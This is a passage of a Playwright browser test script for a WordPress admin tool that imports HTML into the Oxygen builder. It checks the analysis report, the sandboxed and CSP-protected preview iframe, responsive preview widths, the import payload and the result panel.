    assert.ok(!parentState.previewSrcdoc.includes('javascript:'), `Preview srcdoc must not include javascript: URLs (${mode})`);

    await context.close();
    process.stdout.write(`ok - hostile-regression [codeql-11-12-admin-isolation-${mode}]\n`);
  }
}

async function run() {
  fs.mkdirSync(SCREENSHOTS_DIR, { recursive: true });
  const { server, baseUrl, tracker } = await startStaticServer();
  const browser = await chromium.launch({
    executablePath: process.env.OHC_CHROMIUM || '/usr/bin/chromium',
    headless: true
  });

  try {
    const context = await browser.newContext({ viewport: { width: 1440, height: 1000 } });
    const page = await context.newPage();

    const pageErrors = [];
    page.on('pageerror', (err) => pageErrors.push(err.message));
    if (process.env.OHC_UI_DEBUG) page.on('console', (m) => console.error('[console]', m.type(), m.text()));

    const postedImports = [];
    await setupAjaxMock(page, postedImports);

    await page.goto(`${baseUrl}/admin.html`, { waitUntil: 'load' });

    for (const fixture of FIXTURES) {
      const rawHtml = fs.readFileSync(path.join(ROOT, fixture.relPath), 'utf8');
      await page.fill('#ohc-source-html', rawHtml);
      await page.fill('#ohc-draft-title', '');
      await page.click('#ohc-analyze-btn');

      // Wait for analysis section to appear and import button to be enabled
      try {
        await page.waitForSelector('#ohc-analysis-section:not([hidden])', { timeout: 25000 });
      } catch (waitErr) {
        const visible = await page.evaluate(() => Array.from(document.querySelectorAll('[role="alert"], [role="status"], .notice')).map((n) => n.textContent.trim()).filter(Boolean).join(' | '));
        throw new Error(`Analyze did not finish for ${fixture.relPath}. UI says: ${visible || '(nothing)'}; page errors: ${pageErrors.join('; ') || 'none'}`);
      }
      await page.waitForFunction(() => !document.getElementById('ohc-import-btn').disabled, { timeout: 25000 });

      // Assert report rendered with parent-verified facts
      const reportText = await page.textContent('#ohc-report-container');
      assert.ok(reportText && reportText.includes('Elements'), `${fixture.name}: report missing Elements`);
      assert.ok(reportText.includes('Classes created'), `${fixture.name}: report missing Classes created`);
      assert.ok(reportText.includes('Dialect CSS size'), `${fixture.name}: report missing Dialect CSS size`);
      assert.ok(reportText.includes('Links'), `${fixture.name}: report missing Links`);

      // Assert preview iframe has sandbox="" and non-empty srcdoc
      const previewAttrs = await page.evaluate(() => {
        const frame = document.getElementById('ohc-preview-frame');
        return {
          sandbox: frame.getAttribute('sandbox'),
          srcdocLen: (frame.srcdoc || '').length,
          hasCsp: (frame.srcdoc || '').includes('Content-Security-Policy')
        };
      });
      assert.equal(previewAttrs.sandbox, '', `${fixture.name}: preview iframe must have sandbox=""`);
      assert.ok(previewAttrs.srcdocLen > 200, `${fixture.name}: preview srcdoc must be non-empty`);
      assert.ok(previewAttrs.hasCsp, `${fixture.name}: preview srcdoc must include CSP meta`);

      // Item B: test ALL 5 widths — exact iframe width + CSS transform scaling + zero horizontal scrollbar
      for (const w of [1440, 1100, 900, 600, 390]) {
        await page.click(`.ohc-width-btn[data-width="${w}"]`);
        const geom = await page.evaluate(() => {
          const stage = document.getElementById('ohc-preview-stage');
          const frame = document.getElementById('ohc-preview-frame');
          return {
            frameWidth: frame.style.width,
            transform: frame.style.transform,
            stageScrollW: stage.scrollWidth,
            stageClientW: stage.clientWidth
          };
        });
        assert.equal(geom.frameWidth, `${w}px`, `${fixture.name}: width switcher should set ${w}px`);
        assert.ok(
          geom.stageScrollW <= geom.stageClientW + 2,
          `${fixture.name} (${w}px): preview stage overflowed horizontally (${geom.stageScrollW} > ${geom.stageClientW})`
        );
        if (w === 1440) {
          assert.ok(geom.transform && geom.transform.startsWith('scale('), `${fixture.name}: 1440px preview should scale to fit column`);
        }
      }
      await page.click('.ohc-width-btn[data-width="1440"]');

      // Verify draft title auto-populated from source <title>
      const draftTitle = await page.inputValue('#ohc-draft-title');
      assert.ok(draftTitle.length > 0, `${fixture.name}: draft title should populate from <title>`);

      if (fixture.saveScreenshots) {
        const analyzeShot = path.join(SCREENSHOTS_DIR, 'analyze-state.png');
        await page.screenshot({ path: analyzeShot, fullPage: true });
      }

      // Click Import and verify posted payload matches preview and passes dialect-lint.cjs
      const beforeCount = postedImports.length;
      await page.click('#ohc-import-btn');
      await page.waitForSelector('#ohc-result-section:not([hidden])', { timeout: 10000 });
      assert.equal(postedImports.length, beforeCount + 1, `${fixture.name}: import POST should have been sent`);

      // M5: Import button is disabled after successful import and idempotencyKey was sent
      const disabledAfterImport = await page.evaluate(() => document.getElementById('ohc-import-btn').disabled);
      assert.equal(disabledAfterImport, true, `${fixture.name}: Import button must disable after success`);

      const posted = postedImports[postedImports.length - 1];
      assert.ok(posted.options && typeof posted.options.idempotencyKey === 'string' && posted.options.idempotencyKey.length > 8, `${fixture.name}: missing idempotencyKey`);
      assert.ok(posted.payload && typeof posted.payload.html === 'string' && posted.payload.html.length > 0, `${fixture.name}: posted HTML empty`);
      assert.ok(typeof posted.payload.css === 'string' && posted.payload.css.length > 0, `${fixture.name}: posted CSS empty`);

      // H1: preview iframe srcdoc contains the exact posted payload HTML
      const previewSrcdoc = await page.evaluate(() => document.getElementById('ohc-preview-frame').srcdoc || '');
      assert.ok(previewSrcdoc.includes(posted.payload.html), `${fixture.name}: preview srcdoc must contain exact posted payload.html`);

      // Lint the exact payload that would be sent to oxy_html_import_compiled
      lintDialectPayload(fixture.name, posted.payload);

      // Verify result panel rendered links, Undo button, warnings, sanitizer findings
      const resultText = await page.textContent('#ohc-result-container');
      assert.ok(resultText.includes('Edit in Oxygen'), `${fixture.name}: missing Edit in Oxygen button`);
      assert.ok(resultText.includes('View page'), `${fixture.name}: missing View page button`);
      assert.ok(resultText.includes('Undo this import'), `${fixture.name}: missing Undo button`);
      assert.ok(resultText.includes('Converted <button> to a TextLink'), `${fixture.name}: missing verbatim vendor warning`);

      if (fixture.saveScreenshots) {
        const resultShot = path.join(SCREENSHOTS_DIR, 'import-result-state.png');
        await page.screenshot({ path: resultShot, fullPage: true });
      }

      process.stdout.write(`ok - admin-ui [${fixture.name}] (html=${posted.payload.html.length}B, css=${posted.payload.css.length}B, leftover=${(posted.payload.leftoverCss || '').length}B, dialect-lint=PASS)\n`);
    }

    // Item C: verify real vendor host reset URL was fetched rather than bundled fallback
    assert.ok(tracker.vendorHostResetHits >= 1, 'Item C: expected client to fetch siteInfo.hostResetUrl first');
    assert.equal(tracker.bundledHostResetHits, 0, 'Item C: should not fetch bundled fallback when vendor hostResetUrl succeeds');
    process.stdout.write(`ok - admin-ui [vendor-host-reset-fetch]\n`);

    // Item B: narrow viewport puts report below preview with no horizontal overflow
    await page.setViewportSize({ width: 900, height: 1000 });
    await page.waitForTimeout(150);
    const narrowLayout = await page.evaluate(() => {
      const previewRect = document.querySelector('.ohc-preview-pane').getBoundingClientRect();
      const reportRect = document.getElementById('ohc-report-container').getBoundingClientRect();
      const stage = document.getElementById('ohc-preview-stage');
      return {
        reportBelowPreview: reportRect.top >= previewRect.bottom - 2,
        stageScrollW: stage.scrollWidth,
        stageClientW: stage.clientWidth
      };
    });
    assert.equal(narrowLayout.reportBelowPreview, true, 'Item B: report must stack below preview on narrow screens');
    assert.ok(narrowLayout.stageScrollW <= narrowLayout.stageClientW + 2, 'Item B: no horizontal overflow on narrow screen');
    await page.setViewportSize({ width: 1440, height: 1000 });
    process.stdout.write(`ok - admin-ui [narrow-screen-preview-scaling]\n`);

    // M5 + Existing target search + conditional Replace checkbox: switching target re-enables Import!
    await page.click('input[name="ohc_target_mode"][value="existing"]');
    await page.waitForSelector('#ohc-target-existing-panel:not([hidden])', { timeout: 5000 });
    await page.waitForFunction(() => document.getElementById('ohc-target-select').options.length === 2, { timeout: 5000 });
    const reenabledAfterTargetChange = await page.evaluate(() => !document.getElementById('ohc-import-btn').disabled);
    assert.equal(reenabledAfterTargetChange, true, 'M5: changing target after import should re-enable Import button');

    const replaceVisibleForFirst = await page.evaluate(() => !document.getElementById('ohc-replace-wrapper').hidden);
    assert.equal(replaceVisibleForFirst, true, 'Replace checkbox should be visible when post has previous import');

    await page.selectOption('#ohc-target-select', '43');
    const replaceVisibleForSecond = await page.evaluate(() => !document.getElementById('ohc-replace-wrapper').hidden);
    assert.equal(replaceVisibleForSecond, false, 'Replace checkbox should hide when post has no previous import');

    assert.deepEqual(pageErrors, [], `Unexpected page errors: ${pageErrors.join('; ')}`);
    process.stdout.write(`ok - admin-ui [existing-target-replace-toggle]\n`);

    await context.close();

    // Run C5 H1 and M1 hostile PoC regressions
    await runHostileRegressions(browser, baseUrl, tracker);

    process.stdout.write(`Screenshots saved under ${SCREENSHOTS_DIR}\n`);
  } finally {
    await browser.close();
    server.close();
  }
}

run().catch((err) => {
  console.error(err && err.stack ? err.stack : err);
  process.exit(1);
});
